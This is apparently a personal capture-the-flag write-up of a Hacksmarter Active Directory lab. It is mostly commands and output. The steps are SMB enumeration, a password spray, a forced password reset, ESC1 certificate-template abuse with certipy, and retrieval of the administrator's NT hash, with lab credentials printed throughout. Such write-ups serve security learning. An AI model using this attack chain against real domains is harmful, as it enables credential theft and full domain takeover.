# Attacktive Directory
- Platform:  Hacksmarter
- Link: https://www.hacksmarter.org/courses/3d1021e5-39bf-41a6-8120-0d9b3e9c5431/take/welcome-easy-
- OS: 
- Tags: 

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.


DOMAIN=WELCOME.local
IP=10.0.30.53
USER=a.harris
PASS='Welcome2025!@'

## Enumeration 

### smbclient 

```
mbclient //$IP/'Human Resources' -U 'e.hills'                   
Password for [WORKGROUP\e.hills]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sun Sep 14 07:20:17 2025
  ..                                  D        0  Sun Sep 14 04:11:19 2025
  Welcome 2025 Holiday Schedule.pdf      A    84715  Sun Sep 14 06:18:12 2025
  Welcome Benefits.pdf                A    81466  Sun Sep 14 06:18:12 2025
  Welcome Handbook Excerpts.pdf       A    82644  Sun Sep 14 06:18:12 2025
  Welcome Performance Review Guide.pdf      A    79823  Sun Sep 14 06:18:12 2025
  Welcome Start Guide.pdf             A    89511  Sun Sep 14 06:18:12 2025

                15568127 blocks of size 4096. 11923423 blocks available
smb: \> 

```

#### Geting a default credentail **Welcome2025!@** for password spraying

#### Geting users list

```

nxc smb $IP -u "$USER" -p "$PASS" --users 
SMB         10.0.30.53      445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.30.53      445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025! 
SMB         10.0.30.53      445    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
SMB         10.0.30.53      445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.0.30.53      445    DC01             Administrator                 2025-09-13 16:24:04 0       Built-in account for administering the computer/domain 
SMB         10.0.30.53      445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain 
SMB         10.0.30.53      445    DC01             krbtgt                        2025-09-13 16:40:39 0       Key Distribution Center Service Account 
SMB         10.0.30.53      445    DC01             e.hills                       2025-09-13 20:41:15 0        
SMB         10.0.30.53      445    DC01             j.crickets                    2025-09-13 20:43:53 0        
SMB         10.0.30.53      445    DC01             e.blanch                      2025-09-13 20:49:13 0        
SMB         10.0.30.53      445    DC01             i.park                        2025-09-14 04:23:03 0       IT Intern 
SMB         10.0.30.53      445    DC01             j.johnson                     2025-09-13 20:58:15 0        
SMB         10.0.30.53      445    DC01             a.harris                      2025-09-13 20:59:13 0        
SMB         10.0.30.53      445    DC01             svc_ca                        2025-09-14 00:19:35 0        
SMB         10.0.30.53      445    DC01             svc_web                       2025-09-13 21:40:40 0       Web Server in Progress 
SMB         10.0.30.53      445    DC01             [*] Enumerated 11 local users: WELCOME
```

#### spray
```
nxc smb $IP -u users.txt -p 'Welcome2025!@' --continue-on-success 
SMB         10.0.30.53      445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                                             
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\e.hills:Welcome2025!@ STATUS_LOGON_FAILURE 
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\j.crickets:Welcome2025!@ STATUS_LOGON_FAILURE 
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\e.blanch:Welcome2025!@ STATUS_LOGON_FAILURE 
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\i.park:Welcome2025!@ STATUS_LOGON_FAILURE 
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\j.johnson:Welcome2025!@ STATUS_LOGON_FAILURE 
SMB         10.0.30.53      445    DC01             [+] WELCOME.local\a.harris:Welcome2025!@ 
SMB         10.0.30.53      445    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\svc_ca:Welcome2025!@ STATUS_LOGON_FAILURE 
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\svc_web:Welcome2025!@ STATUS_LOGON_FAILURE 


```

DOMAIN=WELCOME.local
IP=10.0.30.53
USER=a.harris
PASS='Welcome2025!@'
TUSER=i.park
### Pivot 

![](assets/Pasted%20image%2020261228204402.png)

#### Force Change Password

```
net rpc password "$TUSER" "newP@ssword2022" -U "$DOMAIN"/"$USER"%"$PASS" -S "$DOMAIN"
```

#### same attack mechod
![](assets/Pasted%20image%2020261228205623.png)

DOMAIN=WELCOME.local
IP=10.0.30.53
USER=i.park
PASS='newP@ssword2022'
	TUSER=svc_ca
TUSER=svc_web

#### 

```
certipy-ad find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $IP -vulnerable -stdout
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 17 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'WELCOME-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'WELCOME-CA'
[*] Checking web enrollment for CA 'WELCOME-CA' @ 'DC01.WELCOME.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : WELCOME-CA
    DNS Name                            : DC01.WELCOME.local
    Certificate Subject                 : CN=WELCOME-CA, DC=WELCOME, DC=local
    Certificate Serial Number           : 6E7A025A45F4E6A14E1F08B77737AFD9
    Certificate Validity Start          : 2025-09-13 16:39:33+00:00
    Certificate Validity End            : 2030-09-13 16:49:33+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : WELCOME.LOCAL\Administrators
      Access Rights
        ManageCa                        : WELCOME.LOCAL\Administrators
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        ManageCertificates              : WELCOME.LOCAL\Administrators
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Enroll                          : WELCOME.LOCAL\Authenticated Users
Certificate Templates
  0
    Template Name                       : Welcome-Template
    Display Name                        : Welcome-Template
    Certificate Authorities             : WELCOME-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : PublishToDs
    Extended Key Usage                  : Server Authentication
                                          Client Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-09-14T03:12:52+00:00
    Template Last Modified              : 2025-10-30T02:19:35+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : WELCOME.LOCAL\svc ca
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : WELCOME.LOCAL\Administrator
        Full Control Principals         : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Owner Principals          : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Dacl Principals           : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Property Enroll           : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
    [+] User Enrollable Principals      : WELCOME.LOCAL\svc ca
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
      ESC17                             : Enrollee supplies subject and template allows server authentication.
    [*] Remarks
      ESC17                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.

```
### Certipy exploit

```
certipy-ad req -u 'svc_ca@WELCOME.local' -p 'newP@ssword2022' -dc-ip '10.0.30.53' -target 'DC01.WELCOME.LOCAL' -ca 'WELCOME-CA' -template 'Welcome-Template' -upn 'administrator@WELCOME.local' -sid 'S-1-5-21-141921413-1529318470-1830575104-500'
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 22
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@WELCOME.local'
[*] Certificate object SID is 'S-1-5-21-141921413-1529318470-1830575104-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'


```

### Get administrator hash

```
certipy-ad auth -pfx administrator.pfx -dc-ip "$IP"
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@WELCOME.local'
[*]     SAN URL SID: 'S-1-5-21-141921413-1529318470-1830575104-500'
[*] Using principal: 'administrator@welcome.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@welcome.local': aad3b435b51404eeaad3b435b51404ee:0cf1b799460a39c852068b7c0574677a

```